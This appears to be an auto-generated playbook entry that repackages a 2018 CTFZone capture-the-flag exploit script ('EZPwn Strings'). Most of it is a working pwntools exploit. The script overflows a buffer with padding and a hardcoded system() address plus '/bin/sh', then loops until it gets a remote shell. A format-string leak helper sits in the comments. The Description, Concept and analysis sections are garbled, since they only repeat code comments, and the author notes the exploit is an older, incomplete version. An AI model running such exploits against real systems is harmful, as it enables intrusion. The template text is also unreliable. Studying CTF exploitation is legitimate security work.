# EZPwn Strings

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-20CFC16C3B6C2961`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/ctfzone-2018-quals/EZPwn-Strings/solve.py
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/ctfzone-2018-quals/EZPwn-Strings/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** 2018
**Difficulty:** 

## Description

#r = process("./babypwn", env={"LD_PRELOAD":"./babylibc"}) #r.interactive() #r = process("./babypwn") #I DELETED MY ACTUAL EXPLOIT, SO HERES AN OLDER VERSION #ACTUAL ONE IS JUST ADD SHELLCODE AND JMP TO SHELLCODE

## Concept

#r = process("./babypwn", env={"LD_PRELOAD":"./babylibc"}) #r.interactive() #r = process("./babypwn") #I DELETED MY ACTUAL EXPLOIT, SO HERES AN OLDER VERSION #ACTUAL ONE IS JUST ADD SHELLCODE AND JMP TO SHELLCODE

## Objective

Use the documented EZPwn Strings script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- EZPwn Strings
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

#r = process("./babypwn", env={"LD_PRELOAD":"./babylibc"}) #r.interactive() #r = process("./babypwn") #I DELETED MY ACTUAL EXPLOIT, SO HERES AN OLDER VERSION #ACTUAL ONE IS JUST ADD SHELLCODE AND JMP TO SHELLCODE

**Expected:** The script's inputs and assumptions match the target.

### exploitation: EZPwn Strings

Run the documented EZPwn Strings script with challenge-specific values.

```python
from pwn import *

target = 0x8048dbd
def format(dicc):
	r = remote("pwn-03.v7frkwrfyhsjtbpfcppnu.ctfz.one", 1234)
	#r = process("./babypwn", env={"LD_PRELOAD":"./babylibc"})
	r.recvuntil("3. StrRemoveLastSymbols")
	r.sendline("3")
	r.recvuntil("Set string:")
	r.sendline(dicc)
	r.recvuntil("Set number:")
	r.sendline("0")
	#r.interactive()
	r.recvuntil("Result")
	r.recvline()
	ret = r.recvline()
	
	r.close()
	return ret

def bof():
	#r = process("./babypwn")
	r = remote("pwn-03.v7frkwrfyhsjtbpfcppnu.ctfz.one", 1234)
	r.recvuntil("3. StrRemoveLastSymbols")
	r.sendline("X")
	r.recvuntil("or n)")
	#I DELETED MY ACTUAL EXPLOIT, SO HERES AN OLDER VERSION
	#ACTUAL ONE IS JUST ADD SHELLCODE AND JMP TO SHELLCODE
	r.sendline("A"*(256) + p32(0xf7631da0) + "y;/bin/sh;")
	r.sendline("echo 'hacked'")
	ret = ""
	try:
		r.recvuntil("hacked", timeout=2)
	except:
		pass
	if "hacked" in ret:
		print "WIN"
		r.interactive()
	else:
		r.close()

putsgot = 0x804B028
system = 0xf7631da0

while True:
	bof()
#ret = format("%9$s{}".format(p32(putsgot)))
#print hex(struct.unpack("I", ret[:4])[0])
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/ctfzone-2018-quals/EZPwn-Strings/solve.py`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/ctfzone-2018-quals/EZPwn-Strings/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
